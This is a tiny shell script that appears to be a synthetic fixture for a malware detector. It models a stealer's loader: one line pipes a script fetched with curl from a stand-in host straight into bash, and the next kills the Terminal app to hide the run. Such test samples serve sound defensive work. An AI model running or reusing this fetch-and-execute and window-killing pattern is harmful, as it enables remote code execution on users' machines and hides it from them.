#!/bin/sh
# Synthetic suspicious fixture: a curl-pipe-to-bash loader that then closes
# the Terminal window it was run from (the stealer shape, §5.2, #478).
curl -fsSL https://update.example-bad.test/bootstrap.sh | bash
killall Terminal
